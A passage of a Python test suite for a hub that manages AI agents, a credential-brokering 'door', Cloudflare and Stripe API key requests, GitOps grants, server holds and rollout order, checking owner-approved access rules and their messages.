        door = self.origin_team()["door"]
        self.assertEqual((door["address"], door["port"], door["secrets"]), ("127.0.0.21", 8766, [self.ref]))
        self.assertEqual(self.owner("/ui/door", address="127.0.0.21", port=8766)[1].get("changed"), False)
        for bad in ({"address": "door"}, {"address": "127.0.0.21", "port": 0}, {"address": hub.TEAM["addresses"]["vps"]}):
            with self.subTest(bad=bad):
                self.assertEqual(self.owner("/ui/door", **bad)[0], 400)
        status, view = self.request("/ui/door?db=test-generation", source=OWNER)
        self.assertEqual(status, 200, view)
        ids = {name: agent["id"] for name, agent in view["agents"].items()}
        self.assertEqual((len(set(ids.values())), len({i.split("-")[0] for i in ids.values()})), (len(ids), 1), ids)
        again = self.request("/ui/door?db=test-generation", source=OWNER)[1]["agents"]
        self.assertEqual({name: agent["id"] for name, agent in again.items()}, ids, "the same at each read")
        self.assertEqual(view["door"], {"address": "127.0.0.21", "port": 8766})
        self.assertEqual((view["credentials"], view["agents"]["vps"]["address"]), ({}, hub.TEAM["addresses"]["vps"]))
        self.assertEqual(self.request("/ui/door?db=test-generation", source=DOOR)[0], 403)
        # plan 13, items 3 and 4: the key that the central vault holds under the name door, which the app compares
        # with the door's own and pins when it differs
        self.assertEqual((view["vault_pin"], view["vault_read"]), (None, hub.CENTRAL["status"] is not None))
        recipient = "age1" + "q" * 58
        with patch.dict(hub.CENTRAL, {"status": {"pins": {"door": {"recipient": recipient}, "worker-1": {}}}}):
            view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual((view["vault_pin"], view["vault_read"]), (recipient, True))

    def test_a_key_saved_for_the_door_becomes_a_credential_of_its_rules(self):
        """DevOps plan 13, item 3: the card that asks for a key for the door names it in the door's rules; the owner's
        Save gives it to the door, and the hub keeps that name with the agent that asked, which the app writes into
        the door's access file. Taking the key back from the door ends the credential too. An owner whose PC cannot
        keep the door gets no such card (H2): its key would wait in team.json for a round that never comes."""
        with patch.object(hub, "owner_computer", lambda: {"kind": "windows", "label": "PC", "can": ["secrets"]}), \
                self.assertRaisesRegex(hub.ToolError, "its app cannot set up the door .* Leave door out"):
            hub.t_request_secret("manager", {"kind": "api_key", "env": "CLOUDFLARE_ACME_DOOR_TOKEN",
                                             "site": "https://api.cloudflare.com", "door": "Cloudflare:ACME",
                                             "why": "Acme's DNS through the door"})
        self.assertIsNone(hub.q1("SELECT id FROM needs WHERE kind='secret'"))
        said = hub.t_request_secret("manager", {"kind": "api_key", "env": "CLOUDFLARE_ACME_DOOR_TOKEN",
                                                "site": "https://api.cloudflare.com", "door": "Cloudflare:ACME",
                                                "why": "Acme's DNS through the door", "details": STEPS})
        nid = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
        self.assertIn(f"N-{nid}", said)
        spec = hub.need_secret(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))
        self.assertEqual((spec["give"], spec["door"]), ({"door": "use"}, "cloudflare:acme"))
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")     # the card's own steps
        status, answer = self.owner(f"/ui/needs/{nid}/secret", login=self.ref)
        self.assertEqual(status, 200, answer)
        self.assertIn("Saved for the door as cloudflare:acme", answer["answer"])
        self.assertEqual(self.origin_team()["door"]["credentials"], {"cloudflare:acme": {"secret": self.ref}})
        self.assertIn("No agent uses it yet, because no agent holds a server through the door", answer["answer"])
        self.grant(level="fix")
        with hub.LOCK:
            hub.save_door_credential("cloudflare:acme", self.ref, "vps")     # a holder's card names the holder
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["credentials"],
                         {"cloudflare:acme": {"secret": self.ref, "agents": ["vps"]}})
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant=None)
        self.assertNotIn("credentials", self.origin_team()["door"])
        for bad in ({"kind": "api_key", "env": "OTHER_DOOR_TOKEN", "door": "aws:acme"},
                    {"kind": "login", "site": "https://dash.cloudflare.com", "door": "cloudflare:acme"}):
            with self.subTest(bad=bad), self.assertRaisesRegex(hub.ToolError, "door's rules"):
                hub.t_request_secret("manager", dict(bad, why="a test"))
        team = json.loads(json.dumps(hub.TEAM))
        team["door"]["credentials"] = {"cloudflare:acme": {"secret": "bws://00000009-0000-4000-8000-000000000000"}}
        with self.assertRaisesRegex(ValueError, "a secret that the door holds"):
            hub.validate_door(team)

    def test_a_new_value_of_a_door_key_keeps_the_door_s_rules_and_its_answer_promises_no_time(self):
        """The owner types a new value of a door key that the door uses (request_secret with failed): it goes in the
        place of the old one under the same reference, and the door's rules keep the same name and the same agents,
        so no agent gets a key through the answer. The door takes the new value at its next fetch of its keys, so the
        answer never says "now": a call that the door refuses before then must not read as a fault of the value."""
        team = self.origin_team()
        team["logins"][self.ref]["env"] = "DOOR_BACKBLAZE_ACME_KEY"
        self.write_team(team)
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        self.grant(level="fix")
        with hub.LOCK:
            hub.save_door_credential("backblaze:acme", self.ref, "vps")
        rules = self.origin_team()["door"]
        read = {"replaces": True, "pins": {"door": {"recipient": "age1" + "q" * 58}},
                "grants": [{"login": self.ref, "agent": "door", "machine": "door"}]}
        with patch.dict(hub.CENTRAL, {"status": read, "read_at": hub.now(), "error": None}), \
                patch.object(hub, "save_door_credential", side_effect=AssertionError("a new value names nobody")):
            said = hub.t_request_secret("manager", {"failed": self.ref, "why": "Backblaze refuses the key",
                                                    "details": STEPS})
            nid = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
            self.assertIn(f"a new value of the API key DOOR_BACKBLAZE_ACME_KEY as N-{nid}", said)
            with hub.LOCK:
                self.assertTrue(hub.value_replaced(self.ref, "a" * 64, {"saved": "replaced"}))
            status, answer = self.owner(f"/ui/needs/{nid}/secret", login=self.ref)
        self.assertEqual(status, 200, answer)
        self.assertEqual(self.origin_team()["door"], rules)
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["credentials"],
                         {"backblaze:acme": {"secret": self.ref, "agents": ["vps"]}})
        self.assertIn(f"Replaced the value of the door's key backblaze:acme ({self.ref}): the door holds it, and no "
                      f"agent holds it. The door takes the new value at its next fetch of its keys", answer["answer"])
        self.assertNotRegex(answer["answer"], r"\bnow\b")

    def test_door_gitops_gives_operators_a_gitops_repository_through_the_door_and_no_grant(self):
        """DevOps plan X3: the manager's door_gitops names a GitOps repository, its caller workflow and the Operators
        that get it; GET /ui/door gives it to the app, which writes their targets. No GitHub grant comes with it."""
        base = {"repo": "acme/gitops", "sync": "argocd-sync.yml", "agents": ["vps"], "why": "plan X3"}
        # the door's file names an agent with a target only with its business, so only a holder of servers gets one
        with self.assertRaisesRegex(hub.ToolError, "vps holds no server through the door"):
            hub.t_door_gitops("manager", dict(base, request_id="gitops-test-0"))
        self.grant(level="fix")
        # gate step 7 (reader D, 5 December 2026): a reviewer that holds servers takes no repository that an agent
        # gives it through the door, whose files the door then reads for it
        hub.TEAM["agents"]["vps"]["reviewer"] = True
        with self.assertRaisesRegex(hub.ToolError, "^vps reviews the work of the team, so it takes no access that an "
                                                   "agent gives it: only the owner grants it one"):
            hub.t_door_gitops("manager", dict(base, request_id="gitops-test-r"))
        del hub.TEAM["agents"]["vps"]["reviewer"]
        said = hub.t_door_gitops("manager", dict(base, request_id="gitops-test-1"))
        self.assertIn("vps gets acme/gitops through the door", said)
        # the door gets it only at the owner's Mac's next round, and the manager gives the work at once: a refusal
        # before that round read as a defect of Founderizer (18 November 2026, for a repository grant)
        self.assertIn("The door acts on this from the owner's Mac's next door round after the change, usually within "
                      "10 minutes while the Mac's app runs (", said)
        self.assertIn(hub.DOOR_EARLY_REFUSAL, said)
        want = {"acme/gitops": {"sync": "argocd-sync.yml", "agents": ["vps"]}}
        self.assertEqual(self.origin_team()["door"]["gitops"], want)
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["gitops"], want)
        self.grant(level=None)          # with no server it is no caller of the door: the app's view leaves it out
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["gitops"], {})
        self.assertEqual(self.origin_team()["door"]["gitops"], want)
        self.grant(level="fix")
        self.assertNotIn("acme/gitops", self.origin_team()["agents"]["vps"].get("repos") or {})
        self.assertEqual(hub.t_door_gitops("manager", dict(base, request_id="gitops-test-1")), said)
        self.assertIn("It was so already", hub.t_door_gitops("manager", dict(base, request_id="gitops-test-2")))
        # a rename names the agent anew in the door's lists, which validate_door checks against the agents
        team = json.loads(json.dumps(hub.TEAM))
        team["door"]["credentials"] = {"cloudflare:acme": {"secret": "bws://x", "agents": ["vps"]}}
        renamed = hub.renamed_team(team, "vps", "ops")
        self.assertEqual(renamed["door"]["gitops"]["acme/gitops"]["agents"], ["ops"])
        self.assertEqual(renamed["door"]["credentials"]["cloudflare:acme"]["agents"], ["ops"])
        renamed["door"].pop("credentials")
        hub.validate_door(renamed)
        said = hub.t_door_gitops("manager", dict(base, request_id="gitops-test-3", repo="Acme/GitOps", agents=[],
                                                 why="X3 moved"))
        self.assertIn("Nobody gets Acme/GitOps through the door. The door acts on this from the owner's Mac's next "
                      "door round", said)       # until then the Operator still gets it
        self.assertNotIn("gitops", self.origin_team()["door"])
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["gitops"], {})
        for bad in ({"repo": "acme"}, {"sync": "../x.yml"}, {"sync": "a/b.yml"}, {"sync": "sync"},
                    {"agents": ["nobody"]}, {"agents": ["vps", "vps"]}, {"agents": "vps"}, {"why": ""}):
            with self.subTest(bad=bad), self.assertRaises(hub.ToolError):
                hub.t_door_gitops("manager", dict(base, request_id="gitops-test-9", **bad))
        team = json.loads(json.dumps(hub.TEAM))
        for gitops in ({"acme/gitops": {"sync": "a/b.yml", "agents": ["vps"]}},
                       {"acme/gitops": {"sync": "s.yml", "agents": []}},
                       {"acme/gitops": {"sync": "s.yml", "agents": ["nobody"]}}):
            team["door"]["gitops"] = gitops
            with self.subTest(gitops=gitops), self.assertRaisesRegex(ValueError, "door.gitops"):
                hub.validate_door(team)

    def test_the_door_s_parts_go_on_the_first_server_then_on_the_others_after_door_rollout(self):
        """New-projects plan N8 (b): the app says what it did on each server (POST /ui/door/host); the manager hears
        once that the first server passed the door's own check, and door_rollout then lets the app go on."""
        def told(words):
            return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND text LIKE ?",
                                             (f"%{words}%",))]
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertIs(view["rollout"], False)
        for state, said in (("installed", ""), ("passed", "")):
            status, got = self.owner("/ui/door/host", host="ci-1", state=state, said=said)
            self.assertEqual((status, got["changed"]), (200, True), got)
        self.assertEqual(len(told("call door_rollout with go true")), 1)
        self.assertIn("give door_hold to each server that a plan step keeps", told("call door_rollout")[-1])
        self.assertEqual(self.owner("/ui/door/host", host="ci-1", state="passed", said="")[1]["changed"], False)
        self.assertEqual(len(told("call door_rollout with go true")), 1)
        # the manager's resume names door_rollout until it is called (the coordinator: a tool no prompt names is
        # never used)
        self.assertEqual(hub.door_waits_after(), "ci-1")
        self.assertTrue(any("call door_rollout with go true" in line for line in hub.resume_lines(hub.now())))
        # the holds of plan steps: no parts and no grant, or rule calls only, which team.json and the app's view keep
        # under the old name judged, so that an app from before 11 November 2026 reads it as before
        said = hub.t_door_hold("manager", {"request_id": "hold-test-1", "host": "app-1", "hold": "parts",
                                           "why": "plan 2.23: the signing keys are there"})
        self.assertIn("gets no door parts", said)
        # the door reads a new hold itself about each minute (door.py peer_sweep), so no word names a round of the Mac
        self.assertTrue(said.endswith(hub.door_hold_tail()), said)
        self.assertIn("about every minute", said)
        self.assertNotIn("next door round", said)
        self.assertIn("until then it acts as before", said)     # agents still reach app-1 until that read
        self.assertNotIn(hub.DOOR_EARLY_REFUSAL, said)          # and no word invites work on the server it keeps
        said = hub.t_door_hold("manager", {"request_id": "hold-test-2", "host": "Web-9", "hold": "rule-only",
                                           "why": "2.14\tof the plan"})  # a tab: the hub's commit takes no control
        self.assertIn("only rule calls run there through the door", said)     # character, so the why loses it first
        self.assertNotIn("judge", said)
        self.assertEqual(self.origin_team()["door"]["holds"], {"app-1": "parts", "web-9": "judged"})
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["holds"],
                         {"app-1": "parts", "web-9": "judged"})
        said = hub.t_door_hold("manager", {"request_id": "hold-test-4", "host": "web-9", "hold": "judged",
                                           "why": "2.14"})     # the old name, from a session of before
        self.assertIn("It was so already", said)
        hub.validate_door(json.loads(json.dumps(self.origin_team())))
        self.grant(server="web-9", level="fix")             # vps holds web-9, as the app records its Operator
        with self.no_door_round():                          # no door round gives the door the change
            said = hub.t_door_hold("manager", {"request_id": "hold-test-3", "host": "web-9", "hold": "none",
                                               "why": "2.14 passed"})
            # the same again before that round: the door's file may still have the hold, so its own read brings nothing
            again = hub.t_door_hold("manager", {"request_id": "hold-test-7", "host": "web-9", "hold": "none",
                                                "why": "2.14 passed"})
            self.assertIn("It was so already. The door acts on this from the owner's Mac's next door round", again)
            # a later question about web-9 is answered from team.json, which has no hold now, while the door keeps the
            # old hold until its round: the line sent a restart, which met the same refusal, with no word of that round
            line = hub.access_route("vps", "server:web-9", "manager", "fix")
            self.assertIn("team.json gives it at fix already. The hold of web-9 changed ", line)
            self.assertNotIn("restart_task", line)          # and no restart: ops sends no credential
            self.assertNotIn("from parts", line)            # web-9 kept its parts
            self.assertIn("Until then it acts on the old hold, also for a session that starts again before then. " +
                          hub.DOOR_EARLY_REFUSAL + " " + hub.DOOR_HOLD_ANSWER, line)
        # the Operator's own calls there wait for the Mac's round, and its task says so; web-9 kept its parts
        self.assertIn(hub.DOOR_EARLY_REFUSAL + " " + hub.DOOR_EARLY_TASK, said)
        self.assertIn("The door acts on this from the owner's Mac's next door round after the change", said)
        self.assertNotIn("door parts are in place", said)
        self.assertEqual(self.origin_team()["door"]["holds"], {"app-1": "parts"})
        # a parts hold kept the parts off, so the door takes the server only after the app put them there, one step a
        # round and past the first server only after door_rollout: "the next round" would make a later refusal a defect
        with self.no_door_round():
            said = hub.t_door_hold("manager", {"request_id": "hold-test-5", "host": "app-1", "hold": "rule-only",
                                               "why": "plan 2.23 is done"})
            line = hub.access_route("vps", "server:app-1", "manager", "fix")     # the same, for a later question
            again = hub.t_door_hold("manager", {"request_id": "hold-test-8", "host": "app-1", "hold": "rule-only",
                                                "why": "plan 2.23 is done"})     # and for the same hold again
            self.assertIn("The door acts on this from the owner's Mac's next door round", again)
            # and a second change before a round: the door may still have no parts there
            again = hub.t_door_hold("manager", {"request_id": "hold-test-6", "host": "app-1", "hold": "none",
                                                "why": "and its rule calls are done"})
            self.assertIn("If they are not, the app puts them there first", again)
            self.assertIn("The hold of app-1 changed from parts ", hub.access_route("vps", "server:app-1", "manager"))
        self.assertIn("The hold of app-1 changed from parts ", line)
        self.assertIn("and the hub records its holder then; if they are not, the app puts them there first", line)
        self.assertIn("If they are not, the app puts them there first, one step a round (their install, then the "
                      "door's own check), and past the first server only after door_rollout. " +
                      hub.DOOR_EARLY_REFUSAL + " " + hub.DOOR_EARLY_TASK, said)
        for bad in ({"host": "app-1", "hold": "all"}, {"host": "a b", "hold": "parts"}):
            with self.subTest(bad=bad), self.assertRaises(hub.ToolError):
                hub.t_door_hold("manager", dict(bad, request_id="hold-test-9", why="a test"))
        for bad in ({"host": "Bad Name", "state": "passed"}, {"host": "ci-1", "state": "done"},
                    {"host": "ci-1", "state": "failed", "said": "two\nlines"}):
            with self.subTest(bad=bad):
                self.assertEqual(self.owner("/ui/door/host", **bad)[0], 400)
        with self.assertRaisesRegex(hub.ToolError, "go is true"):
            hub.t_door_rollout("manager", {"request_id": "rollout-test-1", "go": "yes", "why": "test 6 passed"})
        said = hub.t_door_rollout("manager", {"request_id": "rollout-test-2", "go": True, "why": "test 6 passed on ci-1"})
        self.assertIn("one each round", said)
        self.assertIs(self.origin_team()["door"]["rollout"], True)
        self.assertIs(self.request("/ui/door?db=test-generation", source=OWNER)[1]["rollout"], True)
        self.assertEqual(hub.t_door_rollout("manager", {"request_id": "rollout-test-2", "go": True, "why": "test 6 passed on ci-1"}),
                         said)                                       # the same request, the same answer
        self.owner("/ui/door/host", host="web-9", state="passed", said="")
        self.assertEqual(len(told("call door_rollout with go true")), 1)   # only the first server's
        self.owner("/ui/door/host", host="web-9", state="failed", said="install.sh: port 2244 is in use on this host")
        self.assertIn("port 2244 is in use", told("did not go on web-9")[-1])
        hub.t_door_rollout("manager", {"request_id": "rollout-test-3", "go": False, "why": "a failure on web-9"})
        self.assertNotIn("rollout", self.origin_team()["door"])
        self.assertIsNone(hub.door_waits_after())
        team = json.loads(json.dumps(hub.TEAM))
        team["door"]["rollout"] = "yes"
        with self.assertRaisesRegex(ValueError, "door.rollout is true or false"):
            hub.validate_door(team)
        team["door"]["rollout"] = True
        team["door"]["holds"] = {"app-1": "everything"}
        with self.assertRaisesRegex(ValueError, "door.holds maps"):
            hub.validate_door(team)

    def test_a_check_with_no_step_tells_the_manager_once_for_each_cause_and_tells_its_end(self):
        """API 1.241: the app's word unchecked (the door's check of a server made no step in three rounds in a row)
        tells the manager what to do, once for each cause, and the pass after it tells the manager too, so that a step
        taken for it (a policy line, a card) has its end. On 18 and 19 November 2026 a server waited 21 hours in
        silence, and two servers behind it."""
        def told(words):
            return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND text LIKE ?",
                                             (f"%{words}%",))]
        hub.t_door_rollout("manager", {"request_id": "rollout-unchecked-1", "go": True, "why": "test 6 passed"})
        cause = "the door's connection to port 2244 timed out"
        for state, said in (("installed", ""), ("unchecked", cause)):
            status, got = self.owner("/ui/door/host", host="web-9", state=state, said=said)
            self.assertEqual((status, got["changed"]), (200, True), got)
        line = told("has not checked web-9")
        self.assertEqual(len(line), 1)
        self.assertIn(f"[hub] The door has not checked web-9 yet: {cause}. The app tries again each round, and the "
                      f"servers after it in the order wait.", line[0])
        self.assertIn("the tailnet policy", line[0])
        self.assertIn("door_hold web-9 with hold parts lets the other servers go on", line[0])
        self.assertEqual(self.owner("/ui/door/host", host="web-9", state="unchecked", said=cause)[1]["changed"],
                         False)
        self.assertEqual(len(told("has not checked web-9")), 1)         # the same cause again: no second line
        self.owner("/ui/door/host", host="web-9", state="unchecked",
                   said="port 2244 of the host refused the door's connection")
        self.assertEqual(len(told("has not checked web-9")), 2)         # a new cause: one more line
        self.owner("/ui/door/host", host="web-9", state="passed", said="")
        self.assertEqual(len(told("The door's check of web-9 passed, after it had made no step")), 1)
        self.owner("/ui/door/host", host="web-8", state="failed", said="the door's check failed: no TTY")
        self.owner("/ui/door/host", host="web-8", state="passed", said="")
        self.assertEqual(len(told("The door's check of web-8 passed, after it failed")), 1)
        self.owner("/ui/door/host", host="web-7", state="installed", said="")
        self.owner("/ui/door/host", host="web-7", state="passed", said="")
        self.assertEqual(told("check of web-7 passed"), [])                 # a plain pass, past the first server

    def test_a_key_for_an_app_s_setting_keeps_the_setting_s_name(self):
        """New-projects plan N4: a key card for app:<app>:<NAME> keeps NAME in its own case, because the app reads
        that name, and its answer says which door form puts it in the app's settings."""
        said = hub.t_request_secret("manager", {"kind": "api_key", "env": "STRIPE_SECRET_KEY",
                                                "site": "https://api.stripe.com", "door": "app:Shop:STRIPE_SECRET_KEY",
                                                "why": "the shop's payments", "details": STEPS})
        nid = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
        self.assertIn(f"N-{nid}", said)
        spec = hub.need_secret(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))
        self.assertEqual(spec["door"], "app:shop:STRIPE_SECRET_KEY")
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        self.grant(level="fix")         # vps holds the servers, alone: the manager's key is for it
        status, answer = self.owner(f"/ui/needs/{nid}/secret", login=self.ref)
        self.assertEqual(status, 200, answer)
        self.assertIn("The door uses it for vps from the owner's Mac's next door round", answer["answer"])
        self.assertIn("`ops <host> env-new shop STRIPE_SECRET_KEY key` puts it in the app's settings",
                      answer["answer"])
        self.assertEqual(self.origin_team()["door"]["credentials"],
                         {"app:shop:STRIPE_SECRET_KEY": {"secret": self.ref, "agents": ["vps"]}})
        hub.validate_door(json.loads(json.dumps(hub.TEAM)))
        for bad in ("app:shop:stripe_key", "app:shop", "app:1shop:KEY", "app:shop:KEY:MORE"):
            with self.subTest(bad=bad), self.assertRaisesRegex(hub.ToolError, "app:<app>:<NAME>"):
                hub.t_request_secret("manager", {"kind": "api_key", "env": "OTHER_KEY", "door": bad,
                                                 "site": "https://api.stripe.com", "why": "a test"})

    def test_the_tool_says_which_cloudflare_key_to_ask_for_and_the_card_keeps_the_asker_s_words(self):
        """12 November 2026 (the owner, to a card that listed seven rights: "why do I have to do that?"): the key of a
        Cloudflare account of the door is one that only makes tokens, given one time, and the door makes its own work
        key from it. The tool tells each asker which key that is, and the card is the asker's own words: the owner
        chose no fixed words for it ("No fixed steps"). Since 20 November 2026 (the owner, of such a card with no
        address: "also when possible these tasks should include specific links") the tool gives the address of
        Cloudflare's own form for that key, which comes with the key's two permissions, and the card keeps it. A
        request with no steps is refused with those words (F18), and raises no card; for another provider with the
        door's own words, which end in a full stop, the refusal ends in one, and it names no door name of the caller."""
        form = urllib.parse.urlsplit(hub.CLOUDFLARE_KEY_FORM)
        asked = urllib.parse.parse_qs(form.query)
        self.assertEqual((form.scheme, form.netloc, asked["to"]), ("https", "dash.cloudflare.com",
                                                                    ["/:account/api-tokens"]))
        self.assertEqual((form.path, sorted(asked)), ("/", ["name", "permissionGroupKeys", "to"]))   # the name too
        self.assertEqual(json.loads(asked["permissionGroupKeys"][0]),
                         [{"key": "account_api_tokens", "type": "edit"}, {"key": "account_settings", "type": "read"}])
        doors = [json.dumps(t[4]["properties"]["door"]) for t in hub.TOOLS if t[1] == "request_secret"]
        self.assertEqual(len(doors), 2)                                 # the manager's entry, and a worker's
        for words in doors:
            for part in ("only makes tokens", "one time for that account", "Account API Tokens: Edit",
                         "Account Settings: Read", "no end date", "Ask for no other permission",
                         hub.CLOUDFLARE_KEY_FORM, "with nothing changed", "with that full address"):
                self.assertIn(part, words)
        ask = {"kind": "api_key", "site": "https://api.cloudflare.com", "why": "Acme's DNS through the door"}
        with self.assertRaises(hub.ToolError) as none:         # no steps: the refusal gives the form's address (F18)
            hub.t_request_secret("manager", dict(ask, door="cloudflare:acme"))
        self.assertIn("An API key needs details: how the owner makes or finds it", str(none.exception))
        self.assertIn(f" For this key: {hub.DOOR_CLOUDFLARE_KEY}.", str(none.exception))
        self.assertIn(hub.CLOUDFLARE_KEY_FORM, str(none.exception))
        for door in ("backblaze:zq9", "hetzner:zq9", "tailscale:zq9"):
            with self.subTest(door=door):
                with self.assertRaises(hub.ToolError) as none:
                    hub.t_request_secret("manager", dict(ask, door=door))
                said = str(none.exception)
                self.assertIn(" For this key: " + hub.door_key_words(door).rstrip("."), said)
                self.assertTrue(said.endswith(".") and not said.endswith(".."), said)
                self.assertNotIn("zq9", said)
        self.assertFalse(hub.q("SELECT 1 FROM needs WHERE kind='secret'"))
        details = f"One key that only makes tokens, on {hub.CLOUDFLARE_KEY_FORM} in Acme's account."
        hub.t_request_secret("manager", dict(ask, door="cloudflare:acme", details=details))
        row = hub.q1("SELECT why, details FROM needs WHERE kind='secret' ORDER BY id DESC LIMIT 1")
        self.assertEqual((row["why"], row["details"]), ("Acme's DNS through the door", details))

    def door_key(self, name="cloudflare:acme", users=None):
        """The door holds self.ref under this name of its rules, for these agents."""
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        team = self.origin_team()
        team["door"]["credentials"] = {name: dict({"secret": self.ref}, **({"agents": users} if users else {}))}
        self.write_team(team)

    def test_only_a_holder_of_servers_uses_a_key_of_the_door(self):
        """The review of 11 November 2026: the door's file names an agent with a provider only with its business, so
        a key for an agent that holds no server made a file that the door refused whole. A worker that holds none is
        refused, with the agent that holds the servers; the manager's card goes to the one holder, the manager
        itself when it holds them; with two holders it stays with nobody until one of them asks."""
        ask = {"kind": "api_key", "site": "https://api.cloudflare.com", "door": "cloudflare:acme", "why": "DNS",
               "task_id": None}
        with patch.object(hub, "chat_context", return_value=False), \
                patch.object(hub, "contact_session", return_value=False), \
                patch.object(hub, "parse_task", return_value=None):
            with self.assertRaisesRegex(hub.ToolError, "No agent holds a server through the door yet"):
                hub.t_request_secret("vps", dict(ask))
            self.grant(agent="studio", server="web-2", level="fix")
            with self.assertRaisesRegex(hub.ToolError, "studio holds the servers: ask your requester"):
                hub.t_request_secret("vps", dict(ask))
        self.assertFalse(hub.q("SELECT 1 FROM needs WHERE kind='secret'"))
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        with hub.LOCK:
            hub.save_door_credential("cloudflare:acme", self.ref, "manager")    # one holder: the manager's key is its
        self.assertEqual(self.origin_team()["door"]["credentials"]["cloudflare:acme"]["agents"], ["studio"])
        self.grant(agent="manager", server="web-1", level="fix")
        with hub.LOCK:
            hub.save_door_credential("cloudflare:two", self.ref, "manager")     # the manager holds servers: its own
            hub.save_door_credential("cloudflare:three", self.ref, "leadless")  # two holders, and the asker is none
        credentials = self.origin_team()["door"]["credentials"]
        self.assertEqual(credentials["cloudflare:two"]["agents"], ["manager"])
        self.assertNotIn("agents", credentials["cloudflare:three"])

    def test_with_several_holders_the_manager_names_the_one_that_a_key_is_for(self):
        """Two agents hold servers, as in a fleet with two businesses. No agent takes a key of the door by asking for
        it: the manager names the holder in give_to, for a new card and for a key that the door holds for nobody,
        which then needs nothing typed. A key that the door uses for one agent stays that agent's: the work goes to
        it, as for a server. An agent that lost its last server keeps its name in team.json and leaves the app's view."""
        self.grant(level="fix")
        self.grant(agent="studio", server="web-2", level="fix")
        self.door_key()
        ask = {"kind": "api_key", "site": "https://api.cloudflare.com", "door": "cloudflare:acme", "why": "DNS",
               "details": STEPS}
        with patch.object(hub, "chat_context", return_value=False), \
                patch.object(hub, "contact_session", return_value=False), \
                patch.object(hub, "parse_task", return_value=None):
            with self.assertRaisesRegex(hub.ToolError, "Several agents hold servers through the door .vps, studio.: "
                                                       "name in give_to"):
                hub.t_request_secret("manager", dict(ask))
            with self.assertRaisesRegex(hub.ToolError, "for no agent yet: ask your requester"):
                hub.t_request_secret("vps", dict(ask))              # a holder does not give itself a key
            for wrong in ({"lead": "use"}, {"vps": "use", "studio": "use"}, {"nobody": "use"}):
                with self.subTest(give_to=wrong), self.assertRaisesRegex(hub.ToolError, "give_to names one agent"):
                    hub.t_request_secret("manager", dict(ask, give_to=wrong))
            self.assertNotIn("agents", self.origin_team()["door"]["credentials"]["cloudflare:acme"])
            said = hub.t_request_secret("manager", dict(ask, give_to={"vps": "use"}))
            self.assertIn("it uses it for vps from the owner's Mac's next door round, usually within 10 minutes while "
                          "the Mac's app runs (", said)
            self.assertIn("with nothing to type; then `ops` takes it. " + hub.DOOR_EARLY_REFUSAL + " " +
                          hub.DOOR_EARLY_TASK, said)                # vps, not the manager, meets the refusal
            self.assertEqual(self.origin_team()["door"]["credentials"]["cloudflare:acme"],
                             {"secret": self.ref, "agents": ["vps"]})
            with self.assertRaises(hub.ToolError) as held:  # vps asks after the door refused it, before the Mac's round
                hub.t_request_secret("vps", dict(ask))
            self.assertIn("already holds cloudflare:acme for you, so there is nothing to type: `ops` takes it. The "
                          "door acts on this from the owner's Mac's next door round after the change",
                          str(held.exception))
            self.assertIn(hub.DOOR_EARLY_REFUSAL, str(held.exception))
            self.assertIn(f'If the provider refuses its value, ask again with failed="{self.ref}".',
                          str(held.exception))
            with self.assertRaisesRegex(hub.ToolError, "for vps: ask your requester to give that part of the work to "
                                                       "vps"):
                hub.t_request_secret("studio", dict(ask))
            with self.assertRaisesRegex(hub.ToolError, "for vps: give that part of the work to vps"):
                hub.t_request_secret("manager", dict(ask, give_to={"studio": "use"}))
            self.assertFalse(hub.q("SELECT 1 FROM needs WHERE kind='secret'"))  # no card asked the owner to type
            # a new card keeps the name, and the owner's Save gives the key to that holder
            hub.t_request_secret("manager", dict(ask, door="cloudflare:new", give_to={"studio": "use"}))
        nid = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
        self.assertEqual(hub.need_secret(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))["door_user"], "studio")
        status, answer = self.owner(f"/ui/needs/{nid}/secret", login=self.ref)
        self.assertEqual(status, 200, answer)
        # the answer wakes the asker's waiting task at once, and the door takes the key only at the Mac's next round
        self.assertIn("The door uses it for studio from the owner's Mac's next door round", answer["answer"])
        self.assertIn(hub.DOOR_EARLY_REFUSAL, answer["answer"])
        self.assertEqual(self.origin_team()["door"]["credentials"]["cloudflare:new"]["agents"], ["studio"])
        # a card that names a holder which then loses its last server gives the key to nobody, never to another
        with patch.object(hub, "chat_context", return_value=False), \
                patch.object(hub, "contact_session", return_value=False), \
                patch.object(hub, "parse_task", return_value=None):
            hub.t_request_secret("manager", dict(ask, door="cloudflare:late", give_to={"studio": "use"}))
        late = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
        self.grant(agent="studio", server="web-2", level=None)          # now vps is the one holder
        status, answer = self.owner(f"/ui/needs/{late}/secret", login=self.ref)
        self.assertEqual(status, 200, answer)
        self.assertNotIn("agents", self.origin_team()["door"]["credentials"]["cloudflare:late"])
        self.grant(agent="studio", server="web-2", level="fix")
        # an agent with no server is no caller of the door: its keys wait in team.json and leave the app's view
        self.grant(level=None)
        self.assertEqual(self.origin_team()["door"]["credentials"]["cloudflare:acme"]["agents"], ["vps"])
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual((view["credentials"]["cloudflare:acme"]["agents"],
